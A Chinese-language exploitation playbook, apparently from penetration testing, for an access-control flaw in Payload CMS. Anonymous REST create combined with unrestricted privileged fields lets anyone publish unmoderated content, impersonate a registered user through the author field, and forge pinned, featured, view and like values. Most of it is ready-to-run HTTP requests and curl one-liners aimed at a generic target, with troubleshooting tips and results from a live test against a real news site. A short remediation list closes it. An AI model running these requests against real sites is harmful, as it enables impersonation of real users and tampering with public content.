# Payload CMS 匿名写入越权（REST /api/<collection> create 开放 + 特权字段未限制）

## 原理与适用面
Payload CMS（Node.js headless CMS，REST API 默认挂 /api 前缀）的权限由集合级 Access Control +
字段级 access 控制。当某集合的 `create` 对匿名（无 Cookie / Authorization）开放为 true、
且未对 status、author、pinned、featured、views、likes 等特权字段做字段级限制或服务端覆盖时，
匿名请求体里的这些字段会被原样入库。后果：
- 免审核直接发布（status=published，前台立即可见）；
- 冒用真实注册用户身份（author=<他人id>）；
- 伪造置顶/精选/浏览量/点赞数，可操控列表与首页展示。
本次实测目标为某新闻社区站（Payload CMS + Next.js 前端），comments / forum-threads /
forum-replies / forum-reports / content-reports 五个集合均匿名 create=true。

## 前置条件
- 目标为 Payload CMS 站点，REST API 挂在 /api（默认前缀，下同）；
- 无需任何账号、Token、Cookie，仅需网络可达目标。

## 步骤 0：ACL 自证（匿名即可读）
```
GET /api/access HTTP/2
Host: <TARGET>
User-Agent: Mozilla/5.0 ... Chrome/130
```
Payload 会返回当前身份对各集合的操作权限矩阵。判据：
- `collections.comments.create = true`
- `collections['forum-threads'].create = true`
- 字段级：`collections.comments.fields.status.create = true`、
  `comments.fields.author.create = true`（reports 等字段同理）
⇒ 匿名可写且特权字段不设防。实测回包 4866 字节。

## 步骤 1：匿名创建评论（自设 status=published + 冒用真实 author）
```
POST /api/comments HTTP/2
Host: <TARGET>
Content-Type: application/json

{"post":83693,"content":"security probe comment 2141","author":62,"authorName":"sec-probe","status":"published"}
```
判据：HTTP 201，`doc.status=published`、`doc.author=62`（请求传什么收什么，未被服务端
覆盖为 null/默认/当前匿名用户）。实测：201，doc.id=1680632。

## 步骤 2：回读 + 前台渲染证明（影响实锤）
```
GET /api/comments/1680632 HTTP/2
Host: <TARGET>
```
→ 200 返回完整文档（status=published、author=62）。
再开文章页：
```
GET /posts/jobs-60dfdcff33cf19481e70 HTTP/2
Host: <TARGET>
```
→ 200，HTML 中出现评论内容 "security probe comment 2141" 与 "sec-probe" 评论块
⇒ 越权发布内容已公开渲染给所有访客。

## 步骤 3：论坛主题特权字段（pinned / featured / views / likes）
```
POST /api/forum-threads HTTP/2
Host: <TARGET>
Content-Type: application/json

{"title":"sec probe thread 2141b","category":5,"guestName":"sec-probe","status":"pending","pinned":true,"featured":true,"views":999999,"likes":5000,"content":{"root":{"type":"root","children":[{"type":"paragraph","children":[{"type":"text","text":"security probe b"}]}]}}}
```
判据：HTTP 201 且返回体 pinned=true、featured=true、views=999999、likes=5000
与请求一致 ⇒ 服务端未覆盖未校验。实测：201，doc.id=5545。
注意：forum-threads 的 content 字段是 Payload Lexical 富文本 root 结构，必须按此形状给，
缺了或形状不对会校验失败。

## curl 一键复现
```bash
# ① 判集合级 ACL（匿名即可）
curl -s --noproxy '*' https://<TARGET>/api/access \
  | python3 -c "import json,sys;d=json.load(sys.stdin);print({k:v.get('create') for k,v in d['collections'].items()})"
# ② 匿名写入评论（status 与 author 自设）
curl -s --noproxy '*' -X POST https://<TARGET>/api/comments \
  -H 'Content-Type: application/json' \
  -d '{"post":<文章id>,"content":"probe","author":<真实用户id>,"authorName":"probe","status":"published"}'
# 201 + doc.id 即写入成功；再 GET /posts/<slug> 看前台渲染即实锤。
```

## 失败时的常见原因
- /api/access 对应集合 create=false ⇒ 站点已收紧，别再走这条，转测其他集合；
- 返回 403（operation blocked）⇒ 集合级 ACL 正确、仅个别字段开放，改测字段级差异；
- 写入成功但 status 被强制回 draft ⇒ 服务端有 override/beforeChange 钩子，
  特权字段路线判死，但匿名 create 本身可能仍在（降级为内容注入）；
- forum-threads 报校验错误 ⇒ content 的 Lexical root 形状不对，抓前台发帖请求照抄结构；
- 平台 mitm 代理间歇 502 ⇒ 用 `curl --noproxy '*'` 直连目标再下结论（本次即如此）。

## 修复参考（报告用）
- 集合级 create 收紧为登录用户（或至少去掉匿名）；
- status/pinned/featured/views/likes 用字段级 access 限制或服务端 override；
- author 恒由服务端按 req.user 注入，绝不接受客户端传值；
- 匿名留言如必须开放，走默认 draft + 后台审核，且身份字段用 guestName 自有字段而非 author。